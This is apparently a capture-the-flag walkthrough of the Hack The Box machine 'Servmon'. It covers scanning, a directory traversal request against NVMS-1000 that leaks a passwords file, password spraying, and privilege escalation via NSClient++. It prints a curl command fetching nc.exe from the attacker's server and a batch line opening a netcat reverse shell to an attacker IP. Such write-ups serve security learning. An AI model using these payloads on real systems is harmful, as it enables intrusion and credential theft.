# Servmon

Nmap report:
```bash
Starting Nmap 7.99 ( https://nmap.org ) at 2026-06-19 16:09 -0300
Nmap scan report for servmon.htb (10.129.227.77)
Host is up (0.071s latency).

PORT     STATE SERVICE       VERSION
21/tcp   open  ftp           Microsoft ftpd
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_02-28-22  07:35PM       <DIR>          Users
| ftp-syst: 
|_  SYST: Windows_NT
22/tcp   open  ssh           OpenSSH for_Windows_8.0 (protocol 2.0)
| ssh-hostkey: 
|   3072 c7:1a:f6:81:ca:17:78:d0:27:db:cd:46:2a:09:2b:54 (RSA)
|   256 3e:63:ef:3b:6e:3e:4a:90:f3:4c:02:e9:40:67:2e:42 (ECDSA)
|_  256 5a:48:c8:cd:39:78:21:29:ef:fb:ae:82:1d:03:ad:af (ED25519)
80/tcp   open  http
|_http-title: Site doesn't have a title (text/html).
| fingerprint-strings: 
|   GetRequest, HTTPOptions, RTSPRequest: 
|     HTTP/1.1 200 OK
|     Content-type: text/html
|     Content-Length: 340
|     Connection: close
|     AuthInfo: 
|     <!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
|     <html xmlns="http://www.w3.org/1999/xhtml">
|     <head>
|     <title></title>
|     <script type="text/javascript">
|     window.location.href = "Pages/login.htm";
|     </script>
|     </head>
|     <body>
|     </body>
|     </html>
|   NULL: 
|     HTTP/1.1 408 Request Timeout
|     Content-type: text/html
|     Content-Length: 0
|     Connection: close
|_    AuthInfo:
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
5666/tcp open  tcpwrapped
6063/tcp open  tcpwrapped
6699/tcp open  tcpwrapped
8443/tcp open  ssl/https-alt
| http-title: NSClient++
|_Requested resource was /index.html
| ssl-cert: Subject: commonName=localhost
| Not valid before: 2020-01-14T13:24:20
|_Not valid after:  2021-01-13T13:24:20
| fingerprint-strings: 
|   FourOhFourRequest, HTTPOptions, RTSPRequest, SIPOptions: 
|     HTTP/1.1 404
|     Content-Length: 18
|     Document not found
|   GetRequest: 
|     HTTP/1.1 302
|     Content-Length: 0
|     Location: /index.html
|     iday
|     Sat:Saturday
|     workers
|_    jobs
|_ssl-date: TLS randomness does not represent time
2 services unrecognized despite returning data. If you know the service/version, please submit the following fingerprints at https://nmap.org/cgi-bin/submit.cgi?new-service :
==============NEXT SERVICE FINGERPRINT (SUBMIT INDIVIDUALLY)==============
SF-Port80-TCP:V=7.99%I=7%D=6/19%Time=6A3593EC%P=x86_64-pc-linux-gnu%r(NULL
SF:,6B,"HTTP/1\.1\x20408\x20Request\x20Timeout\r\nContent-type:\x20text/ht
SF:ml\r\nContent-Length:\x200\r\nConnection:\x20close\r\nAuthInfo:\x20\r\n
SF:\r\n")%r(GetRequest,1B4,"HTTP/1\.1\x20200\x20OK\r\nContent-type:\x20tex
SF:t/html\r\nContent-Length:\x20340\r\nConnection:\x20close\r\nAuthInfo:\x
SF:20\r\n\r\n\xef\xbb\xbf<!DOCTYPE\x20html\x20PUBLIC\x20\"-//W3C//DTD\x20X
SF:HTML\x201\.0\x20Transitional//EN\"\x20\"http://www\.w3\.org/TR/xhtml1/D
SF:TD/xhtml1-transitional\.dtd\">\r\n\r\n<html\x20xmlns=\"http://www\.w3\.
SF:org/1999/xhtml\">\r\n<head>\r\n\x20\x20\x20\x20<title></title>\r\n\x20\
SF:x20\x20\x20<script\x20type=\"text/javascript\">\r\n\x20\x20\x20\x20\x20
SF:\x20\x20\x20window\.location\.href\x20=\x20\"Pages/login\.htm\";\r\n\x2
SF:0\x20\x20\x20</script>\r\n</head>\r\n<body>\r\n</body>\r\n</html>\r\n")
SF:%r(HTTPOptions,1B4,"HTTP/1\.1\x20200\x20OK\r\nContent-type:\x20text/htm
SF:l\r\nContent-Length:\x20340\r\nConnection:\x20close\r\nAuthInfo:\x20\r\
SF:n\r\n\xef\xbb\xbf<!DOCTYPE\x20html\x20PUBLIC\x20\"-//W3C//DTD\x20XHTML\
SF:x201\.0\x20Transitional//EN\"\x20\"http://www\.w3\.org/TR/xhtml1/DTD/xh
SF:tml1-transitional\.dtd\">\r\n\r\n<html\x20xmlns=\"http://www\.w3\.org/1
SF:999/xhtml\">\r\n<head>\r\n\x20\x20\x20\x20<title></title>\r\n\x20\x20\x
SF:20\x20<script\x20type=\"text/javascript\">\r\n\x20\x20\x20\x20\x20\x20\
SF:x20\x20window\.location\.href\x20=\x20\"Pages/login\.htm\";\r\n\x20\x20
SF:\x20\x20</script>\r\n</head>\r\n<body>\r\n</body>\r\n</html>\r\n")%r(RT
SF:SPRequest,1B4,"HTTP/1\.1\x20200\x20OK\r\nContent-type:\x20text/html\r\n
SF:Content-Length:\x20340\r\nConnection:\x20close\r\nAuthInfo:\x20\r\n\r\n
SF:\xef\xbb\xbf<!DOCTYPE\x20html\x20PUBLIC\x20\"-//W3C//DTD\x20XHTML\x201\
SF:.0\x20Transitional//EN\"\x20\"http://www\.w3\.org/TR/xhtml1/DTD/xhtml1-
SF:transitional\.dtd\">\r\n\r\n<html\x20xmlns=\"http://www\.w3\.org/1999/x
SF:html\">\r\n<head>\r\n\x20\x20\x20\x20<title></title>\r\n\x20\x20\x20\x2
SF:0<script\x20type=\"text/javascript\">\r\n\x20\x20\x20\x20\x20\x20\x20\x
SF:20window\.location\.href\x20=\x20\"Pages/login\.htm\";\r\n\x20\x20\x20\
SF:x20</script>\r\n</head>\r\n<body>\r\n</body>\r\n</html>\r\n");
==============NEXT SERVICE FINGERPRINT (SUBMIT INDIVIDUALLY)==============
SF-Port8443-TCP:V=7.99%T=SSL%I=7%D=6/19%Time=6A3593F5%P=x86_64-pc-linux-gn
SF:u%r(GetRequest,74,"HTTP/1\.1\x20302\r\nContent-Length:\x200\r\nLocation
SF::\x20/index\.html\r\n\r\n\0\0\0\0\0\0\0\0\0\0iday\0Sat:Saturday\0\0\x12
SF:\x02\x18\0\x1aE\n\x07workers\x12\x0b\n\x04jobs\x12\x03\x18\xce\x01\x12"
SF:)%r(HTTPOptions,36,"HTTP/1\.1\x20404\r\nContent-Length:\x2018\r\n\r\nDo
SF:cument\x20not\x20found")%r(FourOhFourRequest,36,"HTTP/1\.1\x20404\r\nCo
SF:ntent-Length:\x2018\r\n\r\nDocument\x20not\x20found")%r(RTSPRequest,36,
SF:"HTTP/1\.1\x20404\r\nContent-Length:\x2018\r\n\r\nDocument\x20not\x20fo
SF:und")%r(SIPOptions,36,"HTTP/1\.1\x20404\r\nContent-Length:\x2018\r\n\r\
SF:nDocument\x20not\x20found");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: Microsoft Windows Server 2019 (95%), Microsoft Windows 10 1709 - 22H2 (94%), Microsoft Windows 10 1909 (92%), Microsoft Windows 10 1909 - 2004 (92%), Microsoft Windows Server 2012 R2 (92%), Microsoft Windows Server 2022 (92%), Microsoft Windows 11 24H2 - 25H2 (91%), Microsoft Windows Server 2016 (90%), Microsoft Windows 10 21H2 (90%), Microsoft Windows 10 1703 or Windows 11 21H2 - 23H2 (89%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-06-19T19:11:38
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required

TRACEROUTE (using port 22/tcp)
HOP RTT      ADDRESS
1   80.72 ms 10.10.16.1
2   41.84 ms servmon.htb (10.129.227.77)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 142.17 seconds
```

FTP is open for anon login. Inside it we'll gain info on two users: Nathan and Nadine. Inside Nathan's folder We find the following txt file:
```bash
└─$ cat 'Notes to do.txt' 
1) Change the password for NVMS - Complete
2) Lock down the NSClient Access - Complete
3) Upload the passwords
4) Remove public access to NVMS
5) Place the secret files in SharePoint  
```

So nathan left his passwords at his desktop. If we can find a way to GET them we'll probably be able to login as Nathan
Let us go see the website at port 80:
<img width="1918" height="840" alt="image" src="https://github.com/user-attachments/assets/5f4c6d3f-acfd-415f-a6fe-6799a61bdd17" />

The software being used here is NVMS-1000 and if you remember, it has public access. If we google this software we can finf the following PoC for this version: https://www.exploit-db.com/exploits/47774 This is classic directory traversal. Now we must craft the maliciou request to GET the password file. Open Burp on the NVMS page and send a maliciou GET via repeater:
<img width="1581" height="671" alt="image" src="https://github.com/user-attachments/assets/854138d0-fef9-4b7a-93d4-d94ec67eb063" />

This confirms the directory traversal. Now we literally just nedd to navigate to Nathan's Desktop:
```bash
GET /../../../../../../../../../../../../users/nathan/desktop/passwords.txt HTTP/1.1
Host: 12.0.0.1
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3
Accept-Encoding: gzip, deflate
Accept-Language: tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7
Connection: close


```
The reponse is:
```bash
HTTP/1.1 200 OK
Content-type: text/plain
Content-Length: 156
Connection: close
AuthInfo: 

1nsp3ctTh3Way2Mars!
Th3r34r3To0M4nyTrait0r5!
B3WithM30r4ga1n5tMe
L1k3B1gBut7s@W0rk
0nly7h3y0unGWi11F0l10w
IfH3s4b0Utg0t0H1sH0me
Gr4etN3w5w17hMySk1Pa5$
```

Now we have a list of passwords and two usernames: Nathan and Nadine. As per the nmap report we have many open services to spray these passwords on. We have confirmation that we can login as Nadine/L1k3B1gBut7s@W0rk but we should try all protocols.
<img width="1781" height="170" alt="image" src="https://github.com/user-attachments/assets/612151b9-3552-46e8-aa11-b36a746a875f" />

Login via ssh and get shell:
<img width="658" height="791" alt="image" src="https://github.com/user-attachments/assets/9a199e83-6dd3-4d0b-9789-34c903a35297" />

Now if we go back to Program Files, we'll find the service referenced before: NSClient
<img width="1083" height="568" alt="image" src="https://github.com/user-attachments/assets/b78761cb-d893-4d24-a2fd-cb1ae6f082dc" />

Via some quick enumeration we can find the credentials for the software inside the .ini file:
<img width="1080" height="766" alt="image" src="https://github.com/user-attachments/assets/e271c2af-10c1-45cc-83e7-0d3c4d061925" />
<img width="1431" height="231" alt="image" src="https://github.com/user-attachments/assets/ddd319e4-f007-40ad-9331-0ca7720737ea" />

Now port foward 8443 to yourself via ssh, so you can access the NSClient from your own local host:
```bash
ssh nadine@10.129.227.77 -L 8443:127.0.0.1:8443
```
Based on research from Exploit-DB (46802), NSClient++ allows execution of external scripts with SYSTEM privileges.

Get nc.exe from nc github https://github.com/int0x33/nc.exe/ set up a python server:
```bash
python -m http.server
```
<img width="638" height="167" alt="image" src="https://github.com/user-attachments/assets/606e5159-6014-42bf-b728-b14dcd2f7320" />

Then download the nc.exe to the machine:
```bash
curl 10.10.16.69/nc.exe -o C:\programdata\nc.exe
```
<img width="1025" height="117" alt="image" src="https://github.com/user-attachments/assets/71a3a9c4-76e2-4d1a-a589-a90e1cbcbd76" />

And mount the malicious image:
```bash
echo C:\programdata\nc.exe -e cmd.exe 10.10.14.106 4444 > C:\programdata\exploit.bat
```
<img width="1098" height="40" alt="image" src="https://github.com/user-attachments/assets/56ff75a9-ab5d-4bdf-b612-d86d65a0e28a" />

The resulting Program Data directory should be:
<img width="1005" height="265" alt="image" src="https://github.com/user-attachments/assets/3338b53d-1386-4f1d-b991-bef78dfad31b" />

Set up listener:
<img width="617" height="131" alt="image" src="https://github.com/user-attachments/assets/1aa1a218-adc4-44cb-a2ba-9e6aa6e857fc" />

Now login to the service running at port 8443 of your localhost, but beware, the service is feves, very slow and buggy:
<img width="1286" height="542" alt="image" src="https://github.com/user-attachments/assets/5603b625-4248-4ce1-9978-5fa13c7e3ea4" />

make sure these are enabled:
<img width="1423" height="615" alt="image" src="https://github.com/user-attachments/assets/dc1440fe-893c-4e4e-8979-e447a77494ae" />

Go to settings, scrips, external scripts:
<img width="1470" height="746" alt="image" src="https://github.com/user-attachments/assets/67cbfa8e-1d44-4ba7-a4d2-b5fd1ae50dae" />

Add, a new script, follows the imagem below:
<img width="916" height="503" alt="image" src="https://github.com/user-attachments/assets/8d253eee-9972-45db-bd5d-a6177bc74dd8" />

Save configuration and reload the service after:
<img width="700" height="186" alt="image" src="https://github.com/user-attachments/assets/78cfba34-58d2-4d7d-8e61-be1df9a7ef63" />

Execute the foobar script
<img width="1222" height="402" alt="image" src="https://github.com/user-attachments/assets/879ee58c-6cb7-468d-b30d-d53a7194984c" />

Get the root.txt
<img width="728" height="816" alt="image" src="https://github.com/user-attachments/assets/eeb402ae-7011-4851-8561-d2f214a74c0f" />




















